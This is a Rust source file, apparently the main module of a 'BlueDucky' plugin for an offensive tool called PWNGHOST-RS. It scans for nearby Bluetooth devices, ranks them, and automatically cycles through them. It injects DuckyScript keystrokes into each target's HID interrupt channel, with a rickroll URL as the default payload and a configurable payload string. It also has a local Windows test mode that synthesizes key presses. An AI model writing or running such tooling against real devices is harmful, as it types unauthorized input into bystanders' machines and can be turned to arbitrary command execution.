//! BlueDucky: BLE HID keystroke injection for PWNGHOST-RS.
//!
//! Implements the classic BlueDucky technique (HID boot-keyboard reports
//! written to a target's L2CAP HID interrupt channel, PSM 0x11) in Rust.
//! The pure logic (HID encoding, DuckyScript parsing, target scoring,
//! state persistence) is platform-independent and unit-tested; only
//! [`inject`] touches the Bluetooth stack and is Linux-gated.
//!
//! See docs/superpowers/specs/2026-07-31-blueducky-design.md.

pub mod addr;
pub mod hid;
#[cfg(target_os = "linux")]
pub mod inject;
pub mod smart;
pub mod state;

use anyhow::Result;

/// Default state path (device). Windows dev builds keep the state file in the
/// user temp dir instead (no /var/tmp on Windows; also avoids resolving the
/// root-relative path onto the current drive).
pub fn default_state_path() -> std::path::PathBuf {
    #[cfg(not(windows))]
    {
        std::path::PathBuf::from("/var/tmp/pwnghost/blueducky.json")
    }
    #[cfg(windows)]
    {
        std::env::temp_dir().join("pwnghost-blueducky.json")
    }
}

/// Blueducky CLI subcommands, shared with the pwnghost-rs binary.
#[derive(Debug, Clone, clap::Subcommand)]
pub enum BlueduckyCli {
    /// Scan for nearby Bluetooth devices and list them with scores.
    Scan,
    /// Inject the payload into the next target (scan, score, cycle, send).
    /// With --local, skip the scan and inject into THIS machine instead
    /// (Windows dev test -- types into the local session via keybd_event).
    Inject {
        /// Inject into the local machine (no Bluetooth scan).
        #[arg(long)]
        local: bool,
        /// Inject into a specific MAC instead of the auto-picked target --
        /// e.g. one chosen via the web UI's scan + target picker (plan
        /// 007). Skips the scan+score+cycle step entirely, same as --local
        /// does for its synthetic target.
        #[arg(long)]
        target: Option<String>,
    },
    /// Show the current state (success counter, last action).
    Status,
}

/// Run a blueducky subcommand. Returns a process exit code.
pub async fn run_cli(cmd: &BlueduckyCli, config_path: &std::path::Path) -> Result<i32> {
    let config = config::load_config(config_path).await?;
    let store = state::StateStore::new(&default_state_path());
    let opts = PluginOpts::from_config(&config);

    match cmd {
        BlueduckyCli::Status => {
            match store.load() {
                Ok(Some(s)) => {
                    println!(
                        "success_count={} last_action={} last_target={} last_time={}",
                        s.success_count,
                        s.last_action.as_deref().unwrap_or("-"),
                        s.last_target_name
                            .as_deref()
                            .or(s.last_target_mac.as_deref())
                            .unwrap_or("-"),
                        s.last_attempt_unix.unwrap_or(0)
                    );
                }
                Ok(None) => println!("no blueducky activity yet (success_count=0)"),
                Err(e) => {
                    eprintln!("blueducky: failed to read state: {e}");
                    return Ok(1);
                }
            }
            Ok(0)
        }
        BlueduckyCli::Scan => {
            let devices = scan_targets(&opts).await?;
            if devices.is_empty() {
                println!("no Bluetooth devices found");
                return Ok(0);
            }
            let mut scored: Vec<(i32, &smart::Target)> = devices
                .iter()
                .map(|t| (smart::score(t, false), t))
                .collect();
            scored.sort_by(|a, b| b.0.cmp(&a.0));
            for (s, t) in scored {
                println!(
                    "score={s:>4} rssi={} {} {}",
                    t.rssi.map(|r| r.to_string()).unwrap_or_else(|| "-".into()),
                    t.mac,
                    t.name
                );
            }
            Ok(0)
        }
        BlueduckyCli::Inject { local, target } => {
            if !opts.enabled {
                println!("blueducky: disabled ([plugins.blueducky].enabled = false), no-op");
                return Ok(0);
            }
            // ponytail: --local fakes the target so the whole inject pipeline
            // (parse -> reports -> deliver -> state/counter) runs without a
            // Bluetooth stack; the deliver step types into THIS machine.
            let forced = if *local {
                Some(smart::Target {
                    mac: "00:00:00:00:00:00".into(),
                    name: "local".into(),
                    rssi: None,
                })
            } else if let Some(mac) = target {
                Some(smart::Target {
                    mac: mac.clone(),
                    name: "user-selected".into(),
                    rssi: None,
                })
            } else {
                None
            };
            match inject_once(&opts, &store, forced.as_ref()).await {
                Ok(()) => Ok(0),
                Err(e) => {
                    eprintln!("blueducky: {e:#}");
                    Ok(1)
                }
            }
        }
    }
}

/// Blueducky options read from `[plugins.blueducky]`.
#[derive(Debug, Clone)]
pub struct PluginOpts {
    pub enabled: bool,
    /// DuckyScript payload (default: open YouTube rickroll).
    pub payload: String,
    pub scan_seconds: u64,
    pub cooldown_secs: u64,
    pub max_targets: usize,
}

impl PluginOpts {
    pub fn from_config(config: &config::PwnConfig) -> Self {
        let opts = config
            .plugins
            .get("blueducky")
            .map(|p| p.options.clone())
            .unwrap_or_default();
        let get = |k: &str, default: &str| -> String {
            opts.get(k)
                .and_then(|v| v.as_str().map(|s| s.to_string()))
                .unwrap_or_else(|| default.to_string())
        };
        let get_u64 = |k: &str, default: u64| -> u64 {
            opts.get(k).and_then(|v| v.as_u64()).unwrap_or(default)
        };
        Self {
            enabled: config
                .plugins
                .get("blueducky")
                .map(|p| p.enabled)
                .unwrap_or(false),
            payload: get(
                "payload",
                "GUI\nDELAY 500\nSTRING https://www.youtube.com/watch?v=dQw4w9WgXcQ\nENTER",
            ),
            scan_seconds: get_u64("scan_seconds", 8),
            cooldown_secs: get_u64("cooldown_secs", 60),
            max_targets: get_u64("max_targets", 10) as usize,
        }
    }
}

/// Scan, score, pick the next target, inject, and update state.
/// `forced` (--local) bypasses scan+pick and injects into the given target.
async fn inject_once(
    opts: &PluginOpts,
    store: &state::StateStore,
    forced: Option<&smart::Target>,
) -> Result<()> {
    let mut st = store.load()?.unwrap_or_default();

    let (target, now) = match forced {
        Some(t) => (t.clone(), now_unix()),
        None => {
            // Quiet the shared WiFi radio during the scan (BCM43436B0 shares one
            // PHY between WiFi and BT). Same primitive the agent's
            // RadioManager::pause_for_bt_scan uses; iface from config.
            let iface = iface_from_config().await;
            if let Some(i) = &iface {
                let _ = radio::wifi::set_link_state(i, false).await;
            }
            let scan = scan_targets(&opts).await;
            if let Some(i) = &iface {
                let _ = radio::wifi::set_link_state(i, true).await;
            }
            let devices = scan?;
            if devices.is_empty() {
                st.last_action = Some("scan-empty".into());
                st.last_error = Some("no Bluetooth devices found".into());
                st.record_attempt(state::AttemptRecord {
                    target_mac: String::new(),
                    target_name: String::new(),
                    action: "scan-empty".into(),
                    error: Some("no Bluetooth devices found".into()),
                    unix_time: now_unix(),
                });
                store.save(&st)?;
                return Err(anyhow::anyhow!("no Bluetooth devices found"));
            }

            let ranked = smart::rank(&devices, opts.max_targets);
            let now = now_unix();
            let target = smart::pick_next(
                &ranked,
                st.cycle_index,
                opts.cooldown_secs,
                now,
                st.last_target_mac.as_deref(),
                st.last_attempt_unix,
            );
            st.cycle_index = (st.cycle_index + 1) % ranked.len().max(1);
            (target, now)
        }
    };

    let steps = hid::duckyscript_to_steps(&opts.payload)
        .map_err(|e| anyhow::anyhow!("payload error: {e}"))?;

    st.last_target_mac = Some(target.mac.clone());
    st.last_target_name = Some(target.name.clone());
    st.last_action = Some("injecting".into());
    st.last_attempt_unix = Some(now);
    st.last_error = None;

    let ok = inject_target(&target.mac, &steps).await;
    match ok {
        Ok(()) => {
            st.success_count += 1;
            st.last_action = Some("rickroll".into());
            println!(
                "rickroll delivered to {} {} (total={})",
                target.mac, target.name, st.success_count
            );
        }
        Err(ref e) => {
            st.last_action = Some("failed".into());
            st.last_error = Some(format!("{e:#}"));
            eprintln!(
                "blueducky: injection to {} {} failed: {e:#}",
                target.mac, target.name
            );
        }
    }
    st.record_attempt(state::AttemptRecord {
        target_mac: target.mac.clone(),
        target_name: target.name.clone(),
        action: st.last_action.clone().unwrap_or_default(),
        error: st.last_error.clone(),
        unix_time: now,
    });
    store.save(&st)?;
    ok.map(|_| ())
}

/// Scan nearby devices via bluetoothctl (reuses radio's scanner).
async fn scan_targets(opts: &PluginOpts) -> Result<Vec<smart::Target>> {
    let devices = radio::bluetooth::scan_devices(opts.scan_seconds).await?;
    Ok(devices
        .into_iter()
        .map(|d| smart::Target {
            mac: d.mac,
            name: d.name,
            rssi: d.rssi,
        })
        .collect())
}

async fn iface_from_config() -> Option<String> {
    match config::load_config("/etc/pwnghost/config.toml").await {
        Ok(c) => Some(c.main.iface.clone()),
        Err(_) => None,
    }
}

#[cfg(target_os = "linux")]
async fn inject_target(mac: &str, steps: &[hid::HidStep]) -> Result<()> {
    inject::inject_l2cap(mac, steps, 25).await
}

#[cfg(windows)]
async fn inject_target(_mac: &str, steps: &[hid::HidStep]) -> Result<()> {
    inject_local(steps)
}

#[cfg(windows)]
fn inject_local(steps: &[hid::HidStep]) -> Result<()> {
    use hid::HidStep;
    #[link(name = "user32")]
    extern "system" {
        fn keybd_event(bVk: u8, bScan: u8, dwFlags: u32, dwExtraInfo: usize);
    }
    const KEYEVENTF_SCANCODE: u32 = 0x0008;
    const KEYEVENTF_KEYUP: u32 = 0x0002;

    // ponytail: HID boot-keyboard usage IDs ARE USB scan codes, so we pass
    // them straight through keybd_event with KEYEVENTF_SCANCODE -- no
    // HID->VK table needed. This only types into the local session, which
    // is exactly what the Windows test mode is for.
    fn sc_down(sc: u8) {
        unsafe { keybd_event(0, sc, KEYEVENTF_SCANCODE, 0) };
    }
    fn sc_up(sc: u8) {
        unsafe { keybd_event(0, sc, KEYEVENTF_SCANCODE | KEYEVENTF_KEYUP, 0) };
    }
    // USB usage: LeftCtrl=0xE0 LeftShift=0xE1 LeftAlt=0xE2 LeftGui=0xE3
    const MOD_SCANS: [(u8, u8); 4] = [(0x01, 0xE0), (0x02, 0xE1), (0x04, 0xE2), (0x08, 0xE3)];

    for step in steps {
        match step {
            HidStep::Report(report) => {
                if report.len() < 8 {
                    continue;
                }
                let mods = report[0];
                let keys: Vec<u8> = report[2..8].iter().copied().filter(|&k| k != 0).collect();
                // Sync modifier state from the report's modifier byte.
                for (mask, sc) in MOD_SCANS {
                    if mods & mask != 0 {
                        sc_down(sc);
                    } else {
                        sc_up(sc);
                    }
                }
                // Press/release payload keys (usage = scan code).
                if keys.is_empty() {
                    for (_, sc) in MOD_SCANS {
                        sc_up(sc);
                    }
                }
                for &k in &keys {
                    sc_down(k);
                    sc_up(k);
                }
                std::thread::sleep(std::time::Duration::from_millis(5));
            }
            HidStep::Delay(ms) => {
                std::thread::sleep(std::time::Duration::from_millis(*ms));
            }
        }
    }
    // Release all modifiers on exit (belt and braces).
    for (_, sc) in MOD_SCANS {
        sc_up(sc);
    }
    Ok(())
}

#[cfg(all(not(target_os = "linux"), not(windows)))]
async fn inject_target(_mac: &str, _steps: &[hid::HidStep]) -> Result<()> {
    Err(anyhow::anyhow!(
        "L2CAP injection requires Linux (this build is not a Linux target)"
    ))
}

fn now_unix() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}
